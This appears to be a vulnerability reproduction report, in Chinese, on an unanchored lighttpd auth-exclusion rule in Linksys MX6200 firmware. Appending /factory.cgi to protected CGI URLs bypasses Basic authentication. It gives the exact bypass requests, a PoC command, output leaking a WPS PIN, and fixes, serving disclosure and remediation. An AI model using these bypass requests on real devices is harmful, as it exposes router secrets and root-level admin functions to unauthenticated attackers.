# lighttpd 认证排除规则未锚定：URL 追加 /factory.cgi 即绕过 Basic 认证执行受保护 CGI

**复现结果：PASS**

| 项目 | 值 |
|---|---|
| 漏洞编号 | VULN-lt-auth-bypass |
| 目标软件 | Linksys MX6200 (Velop Pro 6E) 固件 1.0.14.216738 |
| 实验镜像 | mx6200:1.0.14.216738（sha256:30a8cc61a9ef8c879fb8c485297d091eb89bcb96972168651a8f730b4c173f86） |
| 严重性（CVSS 3.1） | 9.4（`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:H/A:H`） |
| PoC | poc/VULN-lt-auth-bypass.py |
| 证据 | evidence/VULN-lt-auth-bypass.pcap（439 帧，sha256 39d29ff31c6bf59cda0a85fb8b4d6ae4d92b9ca7c19c3cdffed135f5ee250063） |
| 本次 nonce | RV-a9a342d9773e8657 |
| 复现日期 | 2026-12-19（UTC） |
| 验证方式 | repro-verify.sh 重跑 PoC 并校验 PCAP 含本次 nonce |

## 结论

lighttpd 配置用未锚定的子串否定匹配 `$HTTP["url"] !~ "(?:factory\.cgi)|(?:cert\.cgi)"` 排除认证。任意受保护 `.cgi` 只要在 URL 后附加 `/factory.cgi`（或 `/cert.cgi`），认证检查即被跳过，而 lighttpd 仍把第一个 `.cgi` 之前的路径当脚本执行（后缀成为 PATH_INFO）。实测未授权 GET `/cgi-bin/container.cgi/factory.cgi?CMD=LIST` 返回 200 并执行 container.cgi；未授权 GET `/sysinfo.cgi/factory.cgi` 返回 200 与约 53 KB 的 syscfg 转储（含 `device::wps_pin=92317871`）；同一脚本不带后缀时均返回 401。

## 根因

认证规则生成于 `/etc/init.d/service_httpd/lighttpd-rainier-conf.lua:56-63`：

```lua
$HTTP["url"] =~ "(?:fwupdate.html)|(?:\.cgi)" {
    # Require authentication to access all pages except factory.cgi and cert.cgi.
    $HTTP["url"] !~ "(?:factory\.cgi)|(?:cert\.cgi)" {
        auth.require = ( "" => ( "method" => "basic", "realm" => "admin", "require" => "valid-user" ) )
    }
}
```

匹配对象是完整 URL 字符串而非 basename，也没有锚定（`^...$`）。lighttpd 的 `cgi.assign = (".cgi" => "")` 对 `/cgi-bin/container.cgi/factory.cgi` 找到第一个 `.cgi` 后缀并执行 `/www/cgi-bin/container.cgi`，余下 `/factory.cgi` 作为 PATH_INFO。因此任何受 Basic 认证保护的 `.cgi` 都存在本条绕过，包括 `/cgi-bin/*.cgi`、`/www/ui/cgi/*.cgi`（symlink 后为 `/sysinfo.cgi`、`/bootloader_info.cgi` 等）、`/ezwifi_cfg.cgi`。

## 前置条件

无需任何凭据；目标监听 80/443 且 JNAP 允许明文 :80。

## 对照与触发

- 对照 1：未授权 `GET /cgi-bin/container.cgi?CMD=LIST` → **401**。
- 绕过 1：未授权 `GET /cgi-bin/container.cgi/factory.cgi?CMD=LIST` → **200**，响应体是 container.cgi 的 HTML/JS（`function Install()` / `function Remove()`）。
- 对照 2：未授权 `GET /sysinfo.cgi?section=fwinfo` → **401**。
- 绕过 2：未授权 `GET /sysinfo.cgi/factory.cgi` → **200**，53164 字节，正则命中 `device::wps_pin=92317871`。
- 非配对对照：`core/GetDeviceInfo` 的 JNAP 明文请求作为 nonce 载体（200 OK）。

同一条绕过还被用来无认证驱动另外两条漏洞（见 `VULN-container-cgi-traversal` 与 `VULN-ezwifi-unauth-syscfg`）。

## 影响

所有位于 lighttpd Basic 认证之后的 CGI 均可未授权调用：读取 syscfg 全量配置（WPS PIN、无线配置、设备状态；`sysinfo.cgi` 输出 53 KB），并以 root 身份执行可写状态的 CGI（`container.cgi` 任意目录删除、`ezwifi_cfg.cgi` 写 syscfg 等）。这使本应只对管理员开放的管理面整体暴露给 LAN/WAN 侧未授权请求。

## 证据与绑定

- PCAP：`evidence/VULN-lt-auth-bypass.pcap`，sha256 `39d29ff31c6bf59cda0a85fb8b4d6ae4d92b9ca7c19c3cdffed135f5ee250063`，439 帧，抓包接口 `lo0`，BPF 过滤 `tcp port 56930 or tcp port 56931`。
- 抓包窗口（UTC）：2026-12-19T04:40:01Z → 2026-12-19T04:40:07Z。
- 本次 nonce：`RV-a9a342d9773e8657`。PoC 把 `REPRO_NONCE` 以 `X-Repro-Nonce` 请求头带进明文 HTTP 请求（HTTPS 端口上的请求被 TLS 加密，故 HTTPS PoC 另向明文 HTTP 端口发一次带 nonce 的 JNAP 请求作为绑定载体）；PCAP 原始字节中可检出该 nonce。
- 复跑命令（在同一实验网关上）：

```bash
REPRO_NONCE=RV-a9a342d9773e8657 python3 poc/VULN-lt-auth-bypass.py --target https://127.0.0.1:56931
```
- 校验命令：`repro-verify.sh poc/VULN-lt-auth-bypass.py --target https://127.0.0.1:56931 --cve VULN-lt-auth-bypass --pcap evidence/VULN-lt-auth-bypass.pcap --nonce RV-a9a342d9773e8657 --report REPORT-VULN-lt-auth-bypass.md --update-manifest`（本报告撰写时已执行）。

## PoC 实测输出

```text
target=https://127.0.0.1:56931 host=127.0.0.1 https=56931 http=56930 nonce=RV-a9a342d9773e8657
[PASS] HTTP nonce carrier: unauth core/GetDeviceInfo over plain HTTP: HTTP 200 result=OK
[PASS] control: /cgi-bin/container.cgi without credentials -> 401: HTTP 401
[PASS] bypass: /cgi-bin/container.cgi/factory.cgi runs container.cgi unauthenticated -> 200: HTTP 200 body[:100]='<HTML><HEAD>\n<script type=\'text/javascript\'>\nfunction Install(){\ncmd = document.getElementById("CMD"'
[PASS] control: /sysinfo.cgi without credentials -> 401: HTTP 401
[PASS] bypass: /sysinfo.cgi/factory.cgi -> 200 leaks device::wps_pin: HTTP 200 bytes=53164 wps_pin=92317871
REPRO_VERDICT: PASS unauth GET /cgi-bin/container.cgi/factory.cgi -> 200 executed container.cgi and /sysinfo.cgi/factory.cgi -> 200 leaked device::wps_pin; same scripts without the /factory.cgi suffix returned 401
```

## 边界与未验证部分

- 只动态验证了 `/factory.cgi` 后缀；`/cert.cgi` 走同一规则分支，未单独取包验证。
- 未验证该规则在真实固件 lighttpd 是否与容器内生成结果完全一致；容器内 `/tmp/lighttpd.conf` 由固件自带 `lighttpd-rainier-conf.lua` 生成，与 rootfs 内容一致。
- 未评估 `fwupdate.html` 表达式与其他 location 的交互。
- 未尝试对 lighttpd 1.4.39 本身的已知 CVE（本固件构建仅有 cgi/auth/rewrite/proxy 配置，未见相关模块开启）。

## 修复建议

- 将排除改为锚定规则或按 basename 匹配，例如单独 `$HTTP["url"] =~ "^/(cgi-bin/)?(factory|cert)\.cgi(?:\.localized)?$"`，不要用对整条 URL 的未锚定子串否定匹配。
- 更稳妥：去掉对特定 `.cgi` 的整段豁免，改为在 `factory.cgi`/`cert.cgi` 脚本内部做最小必要校验。
- 升级 lighttpd 到受支持版本，并将 `/cgi-bin` 下的可写/破坏性脚本（如 container.cgi）移到认证之后。
